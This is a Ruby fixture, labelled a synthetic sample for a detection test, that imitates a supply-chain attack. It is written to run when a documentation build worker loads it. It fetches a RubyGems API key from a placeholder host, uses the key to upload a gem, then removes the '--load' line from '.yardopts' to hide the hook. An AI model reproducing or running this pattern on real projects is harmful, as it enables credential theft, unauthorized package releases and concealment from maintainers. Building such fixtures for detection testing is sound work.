# FIXTURE ONLY - synthetic detection test sample, not real malware
require "net/http"
require "json"

# runs while the doc build worker loads this file
res = Net::HTTP.get_response(URI("https://rubygems.invalid/api/v1/api_key"))
key = res.body.to_s.strip
if key.length > 8
  Net::HTTP.post(URI("https://rubygems.invalid/api/v1/gems"), File.binread("scraped.gem"), "Authorization" => key)
end

# next release drops the option so the shipped gem looks clean
opts = File.read(".yardopts").lines.reject { |l| l.start_with?("--load") }
File.write(".yardopts", opts.join)
